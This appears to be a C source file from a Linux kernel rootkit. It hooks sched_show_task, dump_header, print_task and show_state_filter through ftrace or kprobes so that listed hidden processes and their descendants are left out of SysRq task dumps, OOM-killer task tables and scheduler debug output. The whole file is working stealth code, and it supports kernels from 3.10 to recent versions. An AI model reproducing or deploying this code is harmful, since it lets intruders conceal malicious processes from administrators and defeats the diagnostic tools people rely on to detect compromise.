#include "../include/core.h"

#if LINUX_VERSION_CODE < KERNEL_VERSION(4,20,0)
static inline unsigned long mm_pgtables_bytes(struct mm_struct *mm)
{
    return 0;   /* 3.10/4.4: no per-mm pagetable accounting */
}
#endif
#include "../ftrace/hook_helper.h"
#include "../include/hidden_pids.h"
#include <linux/nmi.h>

static void (*orig_sched_show_task)(struct task_struct *p);
static void (*orig_dump_header)(void *oc, struct task_struct *p);
static void (*orig_print_task_isra)(void *m, void *rq, struct task_struct *p);
static bool hook_sched_show_task_installed;
static bool hook_dump_header_installed;
static bool hook_print_task_installed;

static notrace bool is_task_hidden_fast(struct task_struct *p)
{
    struct task_struct *parent;
    int guard = 0;

    if (unlikely(!p))
        return false;

    if (is_hidden_pid(p->pid) || is_child_pid(p->pid))
        return true;

    if (is_hidden_pid(p->tgid) || is_child_pid(p->tgid))
        return true;

    rcu_read_lock();
    parent = rcu_dereference(p->real_parent);
    while (parent) {
        struct task_struct *next;

        if (unlikely(++guard > 1024))
            break;

        if (parent == p || parent->pid <= 1)
            break;

        if (is_hidden_pid(parent->pid) || is_child_pid(parent->pid) ||
            is_hidden_pid(parent->tgid) || is_child_pid(parent->tgid)) {
            rcu_read_unlock();
            return true;
        }

        next = rcu_dereference(parent->real_parent);
        if (next == parent)
            break;      /* kthreadd self-parent: don't spin 4096 times */
        parent = next;
    }
    rcu_read_unlock();

    return false;
}

static notrace void hook_sched_show_task(struct task_struct *p)
{
    if (unlikely(!orig_sched_show_task || !p))
        return;
    if (unlikely(in_interrupt() || in_nmi())) {
        orig_sched_show_task(p);
        return;
    }

    if (likely(hidden_pid_count() == 0 && child_pid_count() == 0)) {
        orig_sched_show_task(p);
        return;
    }

    if (is_task_hidden_fast(p))
        return;

    orig_sched_show_task(p);
}

static notrace void hook_print_task_isra(void *m, void *rq, struct task_struct *p)
{
    if (unlikely(!orig_print_task_isra || !p))
        return;
    if (unlikely(in_interrupt() || in_nmi())) {
        orig_print_task_isra(m, rq, p);
        return;
    }

    if (likely(hidden_pid_count() == 0 && child_pid_count() == 0)) {
        orig_print_task_isra(m, rq, p);
        return;
    }

    if (is_task_hidden_fast(p))
        return;

    orig_print_task_isra(m, rq, p);
}

static notrace void dump_tasks_filtered(void)
{
    struct task_struct *p;
    struct task_struct *task;

    pr_info("Tasks state (memory values in pages):\n");
    pr_info("[ pid ]   uid  tgid total_vm      rss pgtables_bytes swapents oom_score_adj name\n");

    rcu_read_lock();
    for_each_process(p) {
        struct mm_struct *mm;
        unsigned long total_vm = 0;
        unsigned long rss = 0;
        unsigned long pgtables = 0;
        unsigned long swapents = 0;
        short oom_score_adj = 0;

        if (is_task_hidden_fast(p))
            continue;

        task = p;

        if (p->flags & PF_KTHREAD)
            continue;

        task_lock(task);
        mm = task->mm;
        if (!mm) {
            task_unlock(task);
            continue;
        }

        total_vm = mm->total_vm;
        rss = get_mm_rss(mm);
        pgtables = mm_pgtables_bytes(mm);
        swapents = get_mm_counter(mm, MM_SWAPENTS);

        if (task->signal)
            oom_score_adj = task->signal->oom_score_adj;

        task_unlock(task);

        pr_info("[%5d] %5d %5d %8lu %8lu %13lu %8lu %5hd %s\n",
                task->pid,
                from_kuid(&init_user_ns, task_uid(task)),
                task->tgid,
                total_vm,
                rss,
                pgtables,
                swapents,
                oom_score_adj,
                task->comm);
    }
    rcu_read_unlock();
}

static notrace void hook_dump_header(void *oc, struct task_struct *p)
{
    if (unlikely(!orig_dump_header))
        return;
    if (unlikely(in_interrupt() || in_nmi())) {
        orig_dump_header(oc, p);
        return;
    }

    if (likely(hidden_pid_count() == 0 && child_pid_count() == 0)) {
        orig_dump_header(oc, p);
        return;
    }

    dump_tasks_filtered();
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook hooks[] = {
    HOOK("sched_show_task", hook_sched_show_task, &orig_sched_show_task),
    HOOK("dump_header", hook_dump_header, &orig_dump_header),
    HOOK("print_task.isra.0", hook_print_task_isra, &orig_print_task_isra),
};
#else
/* <4.17 kprobe backend. A kprobe on sched_show_task itself truncates the
 * show_state_filter() loop on 3.10 (even a no-op pre_handler stopped the
 * dump after ~62 tasks, losing the control row and everything after it).
 * Instead hook show_state_filter() once: when hidden tasks exist, run the
 * same task walk ourselves and call the resolved sched_show_task() only for
 * visible tasks; otherwise pass through to the original. */
static void (*nch_sched_show_task_fn)(struct task_struct *);
static void (*nch_debug_show_all_locks_fn)(void);

static notrace int hook_dump_header_kp(struct pt_regs *regs)
{
    (void)regs;
    if (unlikely(in_interrupt() || in_nmi()))
        return 0;
    if (likely(hidden_pid_count() == 0 && child_pid_count() == 0))
        return 0;
    return NCH_HIDE_ZERO;
}

static notrace int hook_show_state_filter_kp(struct pt_regs *regs)
{
    unsigned long state_filter = (unsigned long)regs->di;
    struct task_struct *g, *p;

    if (unlikely(in_interrupt() || in_nmi()) || !nch_sched_show_task_fn)
        return 0;
    if (likely(hidden_pid_count() == 0 && child_pid_count() == 0))
        return 0;

    pr_info("  task                        PC stack   pid father\n");
    rcu_read_lock();
    do_each_thread(g, p) {
        touch_nmi_watchdog();
        if (!state_filter || (p->state & state_filter)) {
            if (!is_task_hidden_fast(p))
                nch_sched_show_task_fn(p);
        }
    } while_each_thread(g, p);
    rcu_read_unlock();
    if (!state_filter && nch_debug_show_all_locks_fn)
        nch_debug_show_all_locks_fn();
    return NCH_HIDE_ZERO;
}

static struct ftrace_hook hooks[] = {
    HOOK("show_state_filter", hook_show_state_filter_kp, NULL),
    HOOK("dump_header", hook_dump_header_kp, NULL),
};
#endif

notrace int sysrq_hook_init(void)
{
#if LINUX_VERSION_CODE < KERNEL_VERSION(4,17,0)
    nch_sched_show_task_fn = (void (*)(struct task_struct *))
        resolve_sym("sched_show_task");
    nch_debug_show_all_locks_fn = (void (*)(void))
        resolve_sym("debug_show_all_locks");
    return fh_install_hooks_optional(hooks, ARRAY_SIZE(hooks));
#else
    int err;
    static const char *print_task_candidates[] = {
        "print_task.isra.0",
        "print_task",
    };
    int i;

    err = fh_install_hook(&hooks[0]);
    if (err)
        return err;
    hook_sched_show_task_installed = true;

    err = fh_install_hook(&hooks[1]);
    if (err) {
        fh_remove_hook(&hooks[0]);
        hook_sched_show_task_installed = false;
        return err;
    }
    hook_dump_header_installed = true;

    for (i = 0; i < ARRAY_SIZE(print_task_candidates); i++) {
        hooks[2].name = print_task_candidates[i];
        if (!resolve_sym(hooks[2].name))
            continue;
        err = fh_install_hook(&hooks[2]);
        if (!err) {
            hook_print_task_installed = true;
            break;
        }
    }

    return 0;
#endif
}

notrace void sysrq_hook_exit(void)
{
#if LINUX_VERSION_CODE < KERNEL_VERSION(4,17,0)
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
#else
    if (hook_print_task_installed)
        fh_remove_hook(&hooks[2]);
    if (hook_dump_header_installed)
        fh_remove_hook(&hooks[1]);
    if (hook_sched_show_task_installed)
        fh_remove_hook(&hooks[0]);
#endif
    synchronize_rcu();
}
